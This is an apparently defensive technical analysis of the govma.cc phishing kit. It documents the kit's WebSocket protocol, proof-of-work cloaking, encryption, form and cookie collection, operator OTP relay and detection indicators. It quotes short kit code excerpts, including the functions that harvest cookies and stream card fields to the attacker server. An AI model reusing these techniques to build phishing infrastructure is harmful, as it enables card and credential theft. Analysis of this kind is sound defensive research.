# Kit internals: loader, WebSocket protocol, encryption, operator channel

How the govma.cc kit works, from the two runtimes captured on 27 Nov and 2 Dec 2026:

- the **bootstrap**, inline in the loader page (obfuscated; de-obfuscated for analysis);
- the **kit runtime** `_loader_js` (296,816 bytes), which only arrives over the WebSocket after the proof-of-work.

Excerpts are short and unmodified apart from `…` cuts and the renaming of obfuscated identifiers in the bootstrap.
The full runtime and page templates are not published (SHA-256 in [`../iocs/file_hashes.csv`](../iocs/file_hashes.csv)).

## 1. Kit identity

| Marker | Where | Value |
|---|---|---|
| Template id | loader, `window.__TPL__`, asset paths | `JIEYOUTEMPLATE-20261124215436-7C28` (template built 24 Nov 2026, 21:54:36) |
| Template number | loader | `window.__TPL_ID__ = 16` |
| Redirect target | loader | `window.__OFFICIAL_WEBSITE__ = "https://amendes.justice.gov.ma/"` |
| Prefix | runtime | `jy-btn-loading`, `_jy_uid`, `__JY_ACCESS_DENIED__`, `__jy_payment_result__` … |
| Page notes | `page_content` | 首页 (home), 罚单页 (fine page), 填卡页 (card page) |
| Back office | TCP/8800 | `{"code":10002,"message":"请求未携带token，无权限访问"}` |
| Other modes in the same runtime | runtime | `__SHOPYY_MODE__` (page note `SHOPYY 结账页`, "SHOPYY checkout page"), `__SHOPIFY_SAVE_CHECKOUT__` |

The last row means the same runtime ships code paths for injecting into e-commerce checkouts (SHOPYY, Shopify), not only
for stand-alone fake sites. They are inactive on govma.cc.

## 2. Loader page (HTTP)

The only HTML served over HTTP: a spinner, a Content-Security-Policy, the bootstrap and these globals
([`5676_GET_root_200.http`](../evidence/http/2026-11-27/5676_GET_root_200.http)):

```js
window.__WS_NONCE__ = "75990e1d60a40c5d02a2aaa82acfde83";   // one per page load, sent back on the upgrade
window.__TPL__ = "JIEYOUTEMPLATE-20261124215436-7C28";
window.__TPL_ID__ = 16;
window.__OFFICIAL_WEBSITE__ = "https://amendes.justice.gov.ma/";
window.__RETURN_ALWAYS_HOME__ = 0;
window.__WS_POW_SEED__ = "29893c33bdf9e38ce7581c3358acd8bf";
window.__WS_POW_DIFF__ = 3;
```

Response headers carry `X-Robots-Tag: noindex, nofollow`. The CSP `connect-src` lists seven of the eight geolocation
services (§5.3), `cdn.jsdelivr.net` and `vladmandic.github.io`, which hosts open-source face-detection libraries. Nothing in the
captured code loads from that last host: probably a feature used by other templates of the kit.

## 3. WebSocket protocol

Endpoint: `wss://<host>/ws/user?nonce=<__WS_NONCE__>&userId=u_<18 chars>`. The upgrade request goes through the same
User-Agent filter as the page ([fig06](figures/fig06_ws_device_not_allowed.png)).

| # | Direction | Type | Payload (observed) |
|---|---|---|---|
| 1 | ← | `identity` | `{userId}` |
| 2 | ← | `ws_challenge` | `{seed, difficulty: 3}` |
| 3 | → | `ws_challenge_response` | `{nonce: "87d"}` (hex counter) |
| 4 | ← | `session_ready` | `{preloadCss: null}` |
| 5 | → | `asset_request` | `_loader_js` |
| 6 | ← | `asset_content` | the runtime, 296,816 bytes |
| 7 | ← | `page_content` | `{name, pageNote, htmlLang, openMode, html, css, js, bankLogo}` |
| 8 | → | `customer_sync` | encrypted `{key, iv, data}`, one per change of a field |
| 9 | ← | `submit_ack` | `{message: "Your submission has been received."}` |
| 10 | ← | `instruct` | operator instruction (§6) |
| 11 | → | `instruct_ack` | encrypted |
| · | ← | `kick` · `access_denied` · `error` | session control (§7) |

The full session (66 frames): [`ws_transcript_2026-12-02.md`](../evidence/websocket/ws_transcript_2026-12-02.md).

## 4. Proof-of-work (bootstrap)

```js
case "ws_challenge":
  solveChallenge(msg.payload.seed, msg.payload.difficulty || 4);
  break;

function pow(seed, difficulty, done) {
  var prefix = "";
  for (var i = 0; i < difficulty; i++) prefix += "0";
  var counter = 0, found = false;
  function batch() {
    var jobs = [];
    for (var i = 0; i < 500 && !found; i++) {
      var candidate = (counter + i).toString(16);
      jobs.push(check(seed + candidate, candidate));   // SHA-256 via SubtleCrypto, hex starts with prefix?
    }
    counter += 500;
    Promise.all(jobs).then(function (r) { /* first hit → done(hit), else setTimeout(batch, 0) */ })
      .catch(function (e) { console.error("[Bootstrap] PoW error", e); });
  }
  …
}
// done → send("ws_challenge_response", { nonce: hit })
```

Difficulty 3 means about 4,096 hashes on average: nothing for a phone, but every crawler must execute JavaScript, keep a
WebSocket open and implement the protocol before seeing a single phishing pixel. The default difficulty in the code is 4.
Netcraft describes the same proof-of-work trend in phishing cloaking
([Netcraft](https://www.netcraft.com/blog/detecting-cloaking-geofencing-evasion)).

## 5. Data collection and encryption

### 5.1 Key exchange

```js
_encryptedTypes: ['customer_sync', 'card_submit', 'login_submit', 'await_instruct', 'instruct_ack'],

async init() {
  const res = await fetch(`${_apiPrefix}/api/crypto/key?customerId=${encodeURIComponent(config.userId)}`);
  const data = await res.json();
  if (data.code === 0 && data.data && data.data.publicKey) { … }
```

The key is RSA-2048 and is bound to the `customerId`: the same key was returned 25 minutes apart
([5688](../evidence/http/2026-11-27/5688_crypto_key_200.http), [5736](../evidence/http/2026-11-27/5736_crypto_key_200.http)).

### 5.2 Hybrid encryption, per message

```js
const aesKey = await window.crypto.subtle.generateKey({ name: 'AES-GCM', length: 256 }, true, ['encrypt']);
const iv = window.crypto.getRandomValues(new Uint8Array(12));
const encryptedData = await window.crypto.subtle.encrypt({ name: 'AES-GCM', iv }, aesKey, payloadBytes);
const rawKey = await window.crypto.subtle.exportKey('raw', aesKey);
const encryptedKey = await window.crypto.subtle.encrypt({ name: 'RSA-OAEP' }, this._publicKeyObj, rawKey);
return { key: b64(encryptedKey), iv: b64(iv), data: b64(encryptedData) };
```

A TLS-inspecting proxy sees only ciphertext. The plaintext exists in the page (hooking `crypto.subtle.encrypt`, as
[`tools/capture_kit.py`](../tools/capture_kit.py) does) and on the server.

### 5.3 What is collected

```js
function collectBasicMetadata() {
  const meta = {
    device: parseDeviceInfo(navigator.userAgent),
    browserLanguage: navigator.language || navigator.userLanguage || '',
    timeZone: Intl.DateTimeFormat().resolvedOptions().timeZone || '',
    userAgent: navigator.userAgent || '',
    customerSource: location.hostname || ''
  };
  const cookie = document.cookie || '';
  if (cookie) meta.cookie = cookie;
  return meta;
}
```

Plus IP geolocation, trying eight public services in turn (`IP_API_LIST`): `get.geojs.io`, `ipwho.is`, `ipinfo.io`,
`api.ip.sb`, `ipapi.co`, `freeipapi.com`, `ip-api.com`, `geolocation-db.com`. `ip-api.com` is called over plain HTTP and is
not in the CSP, so on an HTTPS page the browser blocks it. These hostnames are a weak but useful proxy signal when
they appear together right after a visit to an unknown domain.

Every form change is pushed at once:

```js
ws.send('customer_sync', {
  page: config.currentPage,
  pageNote: window.__PAGE_NOTE__ || '',
  currentAction: '',
  data: dataWithMeta          // form fields + metadata
});
```

45 `customer_sync` frames left the browser while test values were typed on the card page, before any click
([fig09](figures/fig09_keystroke_stream.png)).

## 6. Operator channel

`POST /api/customer/submit` on the card step returns
`{"code":0,"data":{"buttonType":"await_instruct","submitId":"submit-…"}}`
([5758](../evidence/http/2026-11-27/5758_submit_200.http)). The page shows a spinner, polls
`GET /api/customer/com-pending?customerId=…` and waits for an `instruct` message:

```js
function _handleInstructPayload(payload, source) {
  const { instructId, action, buttonId, target, message, data: instructData, verificationContext } = payload;
  if (_processedInstructIds.has(instructId)) { _sendInstructAck(instructId); return; }
  if (action !== 'navigate' && action !== 'reject') { … _sendInstructAck(instructId); }
  const _isAuxiliaryAction = action === 'update_qrcode';
  …
```

Values the operator can inject into the next page:

```js
if (instructData?.type === 'otp' && instructData?.otpType === 'phone' && instructData?.value) { … }
else if (instructData?.type === 'voice_otp' && instructData?.value) { … }
else if (instructData?.type === 'dtmf' && instructData?.phone) { … }
…
if (instructData?.type === 'qrcode' && instructData?.value) { … }
```

So the operator, watching the card arrive, can start a real transaction with the bank and push the matching prompt to
the victim: "enter the SMS code", "we are calling you, type the code", a DTMF prompt, or a QR code to scan. The code
typed by the victim goes back as an encrypted `instruct_ack`. **This step was not observed live**: no operator
answered our test sessions.

### 6.1 Hand-off to the real site

When the operator approves, the runtime stores the target in `sessionStorage._approved`. On the next load:

```js
var officialUrl = window.__OFFICIAL_WEBSITE__ || '';
if (officialUrl) {
  setTimeout(function () {
    …
    window.location.replace(url);        // https://amendes.justice.gov.ma/
  }, 5000);
}
```

Five seconds later the victim lands on the genuine Ministry site, which makes the visit look legitimate after the fact.

## 7. Session control and error codes

| Message / code | Effect in the runtime |
|---|---|
| `kick` | reconnects disabled, page reloaded (unless the visitor is already "approved") |
| `access_denied` | reconnects disabled, `window.__JY_ACCESS_DENIED__ = true`, page content replaced |
| `40001` | "Decryption failed": page reloaded after 1 s (a new key exchange) |
| `40002` | verification failed |
| `40003` | request failed |
| `40004` | page not found |
| `40005` | access denied |

`kick` and `access_denied` give the operator a way to throw out a visitor they suspect is a researcher.

## 8. Back office

TCP/8800, Go HTTP API, JSON errors in Chinese, token required. CORS is open (`Access-Control-Allow-Origin: *`) and
the allowed headers include `X-Shopify-Session`, which fits the Shopify checkout mode in the runtime (§1)
([transcript](../evidence/http/from_screenshots/port8800_responses.http), figures
[12a](figures/fig12a_port8800_404_cors.png), [12b](figures/fig12b_port8800_user_detail.png), [12c](figures/fig12c_port8800_methods.png)).
Not tested beyond unauthenticated requests.

## 9. Detection ideas from the internals

- URL paths: `/templates/JIEYOUTEMPLATE-`, `/ws/user?nonce=`, `/api/crypto/key?customerId=u_`, `/api/customer/com-pending?customerId=u_`, `/api/customer/submit`.
- Loader body: `__WS_POW_SEED__`, `__WS_POW_DIFF__`, `__OFFICIAL_WEBSITE__` on the same page.
- WebSocket upgrade answered `403 {"error":"device not allowed"}` to a desktop UA.
- Proxy logs: a new domain followed within seconds by two or more of the geolocation APIs above.
- Rules: [`../detection/`](../detection).

## 10. Compared with a documented kit: JWR

Group-IB's write-up of the JWR kit (Smishing Triad ecosystem, 14 Sep 2026) describes the same business model with a
different code base ([Group-IB](https://www.group-ib.com/blog/smishing-triad-outsider-jwr/)). Useful to avoid mixing the two:

| | govma.cc kit ("Jieyou") | JWR (Group-IB) |
|---|---|---|
| Naming | `JIEYOUTEMPLATE-…`, `jy`/`_jy_`/`__JY_` prefixes | `JWR` / `JWRCVV-` prefixes |
| Transport | WebSocket `/ws/user?nonce=&userId=u_…` + HTTP polling `/api/customer/com-pending` | Web Worker owning a binary WebSocket `/webSocket/QT/<id>/` + 2 s HTTP long-poll, API under `/api/open/` |
| Anti-bot | UA filter on page and upgrade, decoy sites, SHA-256 proof-of-work | not described in the same terms |
| Encryption | AES-256-GCM per message, key wrapped with RSA-OAEP-SHA256 | AES-256-CTR, key sent in clear, no asymmetric wrap |
| Geolocation | 8 services (geojs, ipwho.is, ipinfo, ip.sb, ipapi.co, freeipapi, ip-api.com, geolocation-db) | 4 services (ipinfo, ipapi.co, ip-api.com, httpbin) |
| Operator steps | `instruct`: otp, voice_otp, dtmf, qrcode, navigate, reject | 32 named commands (`to_sms_bank`, `to_success` …) |
| Shop integration | `__SHOPYY_MODE__`, `__SHOPIFY_SAVE_CHECKOUT__` | `JwrIsShopify`, `JwrIsWordPress` |

Same market, same live-OTP model, different developers or at least different products.
